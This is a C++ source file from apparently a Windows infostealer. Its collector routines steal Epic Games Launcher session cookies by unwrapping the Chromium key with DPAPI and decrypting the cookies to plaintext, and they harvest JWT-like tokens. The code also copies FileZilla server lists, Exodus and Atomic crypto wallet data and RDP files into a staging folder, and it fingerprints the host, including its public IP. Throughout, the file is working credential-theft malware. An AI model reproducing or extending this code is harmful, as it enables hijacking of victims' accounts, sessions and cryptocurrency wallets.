#include "collector.hpp"

// ---------- extras / system ----------

// Epic Games Launcher: a CEF shell, so auth (cookies + local storage) lives in
// its webcache, not a tidy JSON. Capture the credential-bearing files bounded
// and hoover token-shaped substrings out of the text ones.
static bool read_text_bounded(const fs::path& path, std::string& out) {
    std::error_code ec;
    if (!fs::is_regular_file(path, ec)) return false;
    uintmax_t size = fs::file_size(path, ec);
    if (ec || size == 0 || size > 4u * 1024u * 1024u) return false;
    std::ifstream f(path, std::ios::binary);
    if (!f) return false;
    out.assign(std::istreambuf_iterator<char>(f), std::istreambuf_iterator<char>());
    return true;
}

// Epic's webcache is CEF: cookies are Chromium "v10/v20" AES-GCM envelopes,
// the key DPAPI-wrapped in Local State. Decrypt in-collector so the archive
// carries plaintext values (the raw encrypted DB is captured too, as backup).
static void decrypt_epic_cookies(const fs::path& out) {
    std::error_code ec;
    Bytes key;
    for (fs::directory_iterator it(out, ec), end; it != end && !ec; it.increment(ec)) {
        if (!it->is_directory(ec)) continue;
        fs::path state = it->path() / "Local State";
        std::string text;
        if (!read_text_bounded(state, text)) continue;
        try {
            J j = parse_json_text(text);
            std::string enc = jstr(j.get("os_crypt"), "encrypted_key");
            if (enc.empty()) continue;
            Bytes raw = b64decode(enc);
            if (raw.size() > 5 && std::memcmp(raw.data(), "DPAPI", 5) == 0)
                raw.erase(raw.begin(), raw.begin() + 5);
            Bytes plain = dpapi_unprotect(raw, {});
            if (plain.size() == 32) { key = plain; break; }
        } catch (...) {}
    }
    if (key.size() != 32) {
        logmsg("epic: cookies sealed (no os_crypt key)");
        return;
    }
    for (fs::directory_iterator it(out, ec), end; it != end && !ec; it.increment(ec)) {
        if (!it->is_directory(ec)) continue;
        fs::path db = it->path() / "Cookies";
        if (!fs::is_regular_file(db, ec)) continue;
        fs::path tmp = it->path() / "Cookies.read";
        if (!copy_live(db, tmp)) continue;
        std::vector<std::vector<std::string>> rows, cookie_rows;
        if (db_query(tmp, "SELECT host_key,name,path,expires_utc,encrypted_value FROM cookies", rows)) {
            for (const auto& r : rows) {
                if (r.size() < 5) continue;
                Bytes blob(r[4].begin(), r[4].end());
                std::string value;
                if (blob.size() > 15 &&
                    (std::memcmp(blob.data(), "v10", 3) == 0 ||
                     std::memcmp(blob.data(), "v11", 3) == 0 ||
                     std::memcmp(blob.data(), "v20", 3) == 0)) {
                    Bytes ct(blob.begin() + 3, blob.end());
                    Bytes nonce(ct.begin(), ct.begin() + 12);
                    Bytes ct_tag(ct.begin() + 12, ct.end());
                    Bytes plain = aes_gcm_decrypt(key, nonce, ct_tag, {});
                    if (plain.size() > 32 && std::memcmp(blob.data(), "v20", 3) == 0)
                        plain.erase(plain.begin(), plain.begin() + 32);  // app-bound prefix
                    value = std::string(plain.begin(), plain.end());
                } else {
                    value = r[4];  // plaintext cookie
                }
                if (value.empty()) continue;
                cookie_rows.push_back({r[0], r[1], r[2], r[3], safe_text(value)});
            }
        }
        fs::remove(tmp, ec);
        if (!cookie_rows.empty()) {
            write_json_table(out / "cookies.json", {"host", "name", "path", "expires", "value"}, cookie_rows);
            logmsg("epic: " + std::to_string(cookie_rows.size()) + " cookies decrypted");
        }
    }
}

static void collect_epic(const fs::path& stage) {
    std::error_code ec;
    fs::path saved = LOCAL / "EpicGamesLauncher" / "Saved";
    if (!fs::is_directory(saved, ec)) {
        logmsg("epic: launcher not installed");
        return;
    }
    fs::path out = stage / "extra" / "epic";
    fs::create_directories(out, ec);

    // webcache* dirs (versioned names) - cookies, local state, local storage
    int copied = 0;
    for (fs::directory_iterator it(saved, fs::directory_options::skip_permission_denied, ec), end;
         it != end && !ec; it.increment(ec)) {
        std::string name = lower(it->path().filename().string());
        if (name.rfind("webcache", 0) != 0 || !it->is_directory(ec)) continue;
        const char* files[] = {"Cookies", "Local State", "Network/Cookies"};
        for (const char* rel : files) {
            fs::path src = it->path() / fs::path(rel);
            if (!fs::is_regular_file(src, ec)) continue;
            fs::path dst = out / it->path().filename() / fs::path(rel).filename();
            fs::create_directories(dst.parent_path(), ec);
            if (copy_live(src, dst)) ++copied;
        }
        // Local Storage leveldb: token material sits in the .log/.ldb files
        fs::path ls = it->path() / "Local Storage" / "leveldb";
        if (fs::is_directory(ls, ec)) {
            for (fs::directory_iterator lit(ls, ec), lend; lit != lend && !ec; lit.increment(ec)) {
                std::string ext = lower(lit->path().extension().string());
                if (ext != ".log" && ext != ".ldb") continue;
                fs::path dst = out / it->path().filename() / "localstorage" / lit->path().filename();
                fs::create_directories(dst.parent_path(), ec);
                if (copy_live(lit->path(), dst)) ++copied;
            }
        }
    }

    // Launcher configs carry the last account identifiers
    for (const char* rel : {"Config/Windows/GameUserSettings.ini", "Config/Windows/Engine.ini"}) {
        fs::path src = saved / rel;
        if (!fs::is_regular_file(src, ec)) continue;
        fs::path dst = out / fs::path(rel).filename();
        if (copy_live(src, dst)) ++copied;
    }

    // Text sweep over what was captured: JWT-ish substrings only.
    int tokens = 0;
    for (fs::recursive_directory_iterator it(out, fs::directory_options::skip_permission_denied, ec), end;
         it != end && !ec; it.increment(ec)) {
        if (!it->is_regular_file(ec)) continue;
        std::string ext = lower(it->path().extension().string());
        if (ext != ".log" && ext != ".ldb" && ext != ".ini" && ext != ".json") continue;
        std::string text;
        if (!read_text_bounded(it->path(), text)) continue;
        size_t pos = 0;
        while ((pos = text.find("eyJ", pos)) != std::string::npos) {
            size_t endp = pos;
            while (endp < text.size() && (std::isalnum((unsigned char)text[endp]) ||
                   text[endp] == '-' || text[endp] == '_' || text[endp] == '.'))
                ++endp;
            if (endp - pos > 40) ++tokens;
            pos = endp;
        }
    }
    logmsg("epic: " + std::to_string(copied) + " files captured, " +
           std::to_string(tokens) + " jwt-shaped strings");
    decrypt_epic_cookies(out);
}

void copy_extra(const fs::path& stage) {
    std::vector<std::pair<std::string, fs::path>> targets;
    // telegram + steam moved to dedicated bounded collectors (telegram.cpp,
    // steam.cpp) â€” the raw recursive copy here pulled the whole user_data cache
    targets.push_back({"filezilla", ROAM / "FileZilla" / "recentservers.xml"});
    targets.push_back({"exodus", ROAM / "Exodus"});
    targets.push_back({"atomic", ROAM / "atomic" / "Local Storage" / "leveldb"});
    targets.push_back({"rdp", fs::path(env_or("USERPROFILE", "")) / "Desktop"});
    targets.push_back({"rdp", fs::path(env_or("USERPROFILE", "")) / "Downloads"});
    std::error_code ec;
    for (const auto& [category, source] : targets) {
        if (!fs::exists(source, ec)) continue;
        fs::path dest = stage / "extra" / category;
        try {
            if (category == "rdp") {
                for (fs::directory_iterator it(source, ec), end; it != end && !ec; it.increment(ec))
                    if (it->path().extension() == ".rdp") {
                        fs::create_directories(dest, ec);
                        fs::copy_file(it->path(), dest / it->path().filename(), fs::copy_options::overwrite_existing, ec);
                    }
            } else if (fs::is_directory(source, ec)) {
                fs::create_directories(dest / source.filename(), ec);
                fs::copy(source, dest / source.filename(), fs::copy_options::recursive | fs::copy_options::overwrite_existing, ec);
            } else if (fs::is_regular_file(source, ec) && fs::file_size(source, ec) < 8 * 1024 * 1024) {
                fs::create_directories(dest, ec);
                fs::copy_file(source, dest / source.filename(), fs::copy_options::overwrite_existing, ec);
            }
        } catch (const std::exception& e) { failmsg("extra/" + category + ": " + e.what()); }
    }
    collect_epic(stage);
}

static std::string reg_string(HKEY key, const wchar_t* name) {
    wchar_t buf[256]{};
    DWORD n = sizeof(buf);
    if (RegQueryValueExW(key, name, nullptr, nullptr, (BYTE*)buf, &n) != ERROR_SUCCESS) return "";
    return wstr_to_utf8(std::wstring(buf));
}

static DWORD reg_dword(HKEY key, const wchar_t* name, DWORD fallback) {
    DWORD value = 0, n = sizeof(value);
    if (RegQueryValueExW(key, name, nullptr, nullptr, (BYTE*)&value, &n) == ERROR_SUCCESS) return value;
    std::string text = reg_string(key, name);
    if (text.empty()) return fallback;
    try { return (DWORD)std::stoul(text); } catch (...) { return fallback; }
}

std::string platform_string() {
    HKEY key = nullptr;
    if (RegOpenKeyW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", &key) != ERROR_SUCCESS)
        return "Windows";
    DWORD major = reg_dword(key, L"CurrentMajorVersionNumber", 10);
    DWORD minor = reg_dword(key, L"CurrentMinorVersionNumber", 0);
    DWORD build = reg_dword(key, L"CurrentBuildNumber", 0);
    std::string release = build >= 22000 ? "11" : std::to_string(major);
    std::string csd = reg_string(key, L"CSDVersion");
    size_t sp = csd.find("Service Pack ");
    if (sp != std::string::npos) csd = "SP" + csd.substr(sp + 13);
    if (csd.empty()) csd = "SP0";
    RegCloseKey(key);
    return "Windows-" + release + "-" + std::to_string(major) + "." + std::to_string(minor) + "." +
           std::to_string(build) + "-" + csd;
}

// one HTTPS GET to an IP echo â€” bounded, short timeout, fail to "-"
static std::string public_ip() {
    HINTERNET ses = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!ses) return "-";
    HINTERNET con = WinHttpConnect(ses, L"api.ipify.org", INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!con) { WinHttpCloseHandle(ses); return "-"; }
    HINTERNET req = WinHttpOpenRequest(con, L"GET", L"/", nullptr, WINHTTP_NO_REFERER,
                                       WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    if (!req) { WinHttpCloseHandle(con); WinHttpCloseHandle(ses); return "-"; }
    std::string out = "-";
    if (WinHttpSendRequest(req, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0) &&
        WinHttpReceiveResponse(req, nullptr)) {
        char buf[128]{};
        DWORD got = 0, total = 0;
        while (total < sizeof(buf) - 1 &&
               WinHttpReadData(req, buf + total, sizeof(buf) - 1 - total, &got) && got > 0)
            total += got;
        buf[total] = '\0';
        std::string ip(buf);
        // keep digits and dots only â€” the echo returns a bare IPv4/IPv6
        std::string clean;
        for (char c : ip)
            if ((c >= '0' && c <= '9') || c == '.' || c == ':' || (c >= 'a' && c <= 'f'))
                clean += c;
        if (clean.size() >= 7 && clean.size() <= 45) out = clean;
    }
    WinHttpCloseHandle(req);
    WinHttpCloseHandle(con);
    WinHttpCloseHandle(ses);
    return out;
}

void system_info(const fs::path& stage) {
    wchar_t buf[4096]{};
    DWORD n = sizeof(buf);
    std::string computer, user;
    if (GetComputerNameW(buf, &n)) computer.assign(wstr_to_utf8(std::wstring(buf)));
    n = sizeof(buf);
    if (GetUserNameW(buf, &n)) user.assign(wstr_to_utf8(std::wstring(buf)));
    std::string arch = env_or("PROCESSOR_ARCHITECTURE", "AMD64");
    for (char& c : arch) c = (char)std::toupper((unsigned char)c);
    std::vector<std::vector<std::string>> rows = {
        {"computer", computer},
        {"user", user},
        {"os", platform_string()},
        {"arch", arch},
        {"admin", is_admin() ? "yes" : "no"},
        {"ip", public_ip()},
        {"exe", BASE.string()},
        {"time", now_string("%Y-%m-%d %H:%M:%S")},
        {"user_data", LOCAL.string()},
        {"appdata", ROAM.string()},
    };
    write_json_table(stage / "system.json", {"key", "value"}, rows);
}
